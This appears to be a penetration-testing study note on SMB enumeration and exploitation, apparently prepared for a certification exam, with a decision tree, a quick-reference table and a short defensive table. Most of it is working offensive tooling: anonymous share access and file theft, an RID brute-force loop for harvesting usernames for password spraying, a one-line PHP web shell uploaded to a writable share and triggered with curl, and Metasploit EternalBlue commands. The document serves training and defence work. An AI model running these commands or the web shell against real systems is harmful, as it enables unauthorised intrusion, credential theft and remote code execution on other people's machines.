# 07 — SMB Enumeration
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

> [!TLDR]
> **WHEN:** Port 139 (NetBIOS) or 445 (SMB) is open.
>
> **FLOW:** NULL SESSION → LIST SHARES → ENUM USERS/RIDS → CHECK VULNS (EternalBlue/SambaCry)
>
> **PRIMARY CHECKS:** `smbclient -N -L`, `rpcclient`, `crackmapexec`, `enum4linux-ng`
>
> **GOAL:** Access shared files, enumerate valid users via RID cycling, and identify critical RCE vulnerabilities.

---

## 🎯 OBJECTIVE

Exploit misconfigured Samba/Windows shares to access sensitive data, enumerate domain/workgroup users for password spraying, and identify unpatched services vulnerable to remote code execution.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Nmap Service & Script Scan
sudo nmap -p 139,445 \
--script smb-os-discovery,smb-enum-shares,smb-vuln-ms17-010,smb-vuln-cve-2017-7494 \
-sV 10.129.106.82 \
-oA scans/smb_enum

# CrackMapExec (Fast Overview)
crackmapexec smb 172.16.5.25 --shares -u '' -p ''
```

## Manual

### Null Session Check

```bash
# List shares anonymously
smbclient -N -L //172.16.5.25

# Connect to a share
smbclient -N //172.16.5.25/<SHARE_NAME>
```

> [!CHECK]  
> **Look for:**
> - `Anonymous login successful`.
> - Writable shares (`READ, WRITE`).
> - Hidden shares (`$` suffix, e.g., `C$`, `ADMIN$`).
> - Version info (Samba 4.6.2 vs Windows Server 2019).

---

# 🧭 02 — DECISION TREE

```text
                     SMB PORT OPEN
                          │
                          ▼
                 Null Session?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              List Shares     Try Default Creds
              (smbclient -L)  (admin/admin)
                    │           │
                    ▼           ▼
              Writable Share? Enum Users (RPC)
                    │           │
                   YES          YES
                    │           │
                    ▼           ▼
              Upload Web Shell RID Brute Force
              (RCE Vector)    (Users.txt)
                    │           │
                    NO          NO
                    │           │
                    ▼           ▼
              Read Sensitive  Check Vulns
              Files (Configs) (EternalBlue/SambaCry)
                    │           │
                    ▼           ▼
              Find Creds      Exploit RCE
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Share Access & Data Extraction

> [!WHEN]  
> Anonymous or guest access is allowed on a share.

### CHECK

```bash
smbclient -N -L //172.16.5.25
# Output: notes READ,WRITE
```

### EXPLOIT

```bash
# Connect and download files
smbclient -N //172.16.5.25/notes
smb: \> ls
smb: \> get config.php
smb: \> mget *.txt
```

### VERIFY

Search downloaded files for credentials, API keys, or internal IPs.

---

## Attack Vector 2 — User Enumeration (RID Cycling)

> [!WHEN]  
> You have null session access or valid low-priv credentials.

### CHECK

```bash
# Connect via RPC
rpcclient -U "" -N 172.16.5.25
```

### EXPLOIT

```bash
# Enumerate Domain Users
rpcclient $> enumdomusers
# Output: user:[mrb3n] rid:[0x3e8]

# Brute Force RIDs (500-1100)
for i in $(seq 500 1100); do
    rpcclient -N -U "" 172.16.5.25 -c "queryuser 0x$(printf '%x\n' $i)" | grep "User Name"
done
```

### NEXT

Use discovered usernames for **Password Spraying** (see **05_CREDENTIALS**).

---

## Attack Vector 3 — Web Shell Upload (RCE)

> [!WHEN]  
> A writable share is mapped to a web directory (e.g., `/var/www/html`).

### CHECK

```bash
smbclient -N //172.16.5.25/webshare
smb: \> put test.txt
# Verify via browser: http://172.16.5.25/test.txt
```

### EXPLOIT

```bash
# Upload PHP Shell
echo '<?php system($_GET["cmd"]); ?>' > shell.php
smbclient -N //172.16.5.25/webshare
smb: \> put shell.php
```

### VERIFY

```bash
curl "http://172.16.5.25/shell.php?cmd=id"
```

---

## Attack Vector 4 — Critical Vulnerabilities (EternalBlue/SambaCry)

> [!WHEN]  
> Nmap scripts flag the target as vulnerable.

### CHECK

```bash
# EternalBlue (Windows)
nmap -p 445 --script smb-vuln-ms17-010 172.16.5.25

# SambaCry (Linux/Samba)
nmap -p 445 --script smb-vuln-cve2017-7494 172.16.5.25
```

### EXPLOIT

```bash
# Metasploit EternalBlue
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 172.16.5.25
exploit

# SambaCry (Requires write access + known path)
# Upload malicious .so file to writable share
# Trigger by connecting to share
```

> [!WARNING]  
> EternalBlue can crash the target if it fails. Use with caution in exams.

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify file access
cat config.php

# Verify user list
cat users.txt

# Verify RCE
whoami
```

> [!SUCCESS]  
> You have enumerated users, accessed sensitive data, or gained a shell.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove uploaded files from writable shares.

```bash
smbclient -N //172.16.5.25/webshare
smb: \> del shell.php
smb: \> del test.txt
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SMB ENUMERATION
│
├── Null Session (smbclient -L)
├── List Shares (Read/Write?)
├── Enum Users (rpcclient / RID Brute)
├── Check Vulns (EternalBlue/SambaCry)
└── Extract Creds / Upload Shell
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|List Shares|`smbclient -N -L //172.16.5.25`|
|Connect Share|`smbclient -N //172.16.5.25/<SHARE>`|
|RPC Connect|`rpcclient -U "" -N 172.16.5.25`|
|Enum Users|`rpcclient $> enumdomusers`|
|RID Brute|`for i in {500..1100}; do ... queryuser ...`|
|CME Shares|`crackmapexec smb 172.16.5.25 --shares -u '' -p ''`|
|Enum4Linux|`enum4linux-ng.py -A 172.16.5.25`|
|EternalBlue|`nmap -p 445 --script smb-vuln-ms17-010 172.16.5.25`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Null Session|Anonymous login logs|Disable `map to guest = bad user`|
|RID Cycling|High volume RPC queries|Restrict anonymous SID/Name translation|
|EternalBlue|Exploit signatures|Patch MS17-010; Disable SMBv1|
|SambaCry|Unexpected .so loads|Patch Samba; Restrict write access|
|Data Theft|Large file transfers|Audit share permissions|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **SMB is the backbone of Windows networks.** Even in Linux environments (Samba), it’s often the easiest path to initial access via anonymous shares or the first step in enumerating users for the entire domain.

> [!TLDR]  
> **1. Null Session → 2. List Shares → 3. Enum Users (RID) → 4. Check Vulns → 5. Spray Passwords.**

---

Next: **08_RPC**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

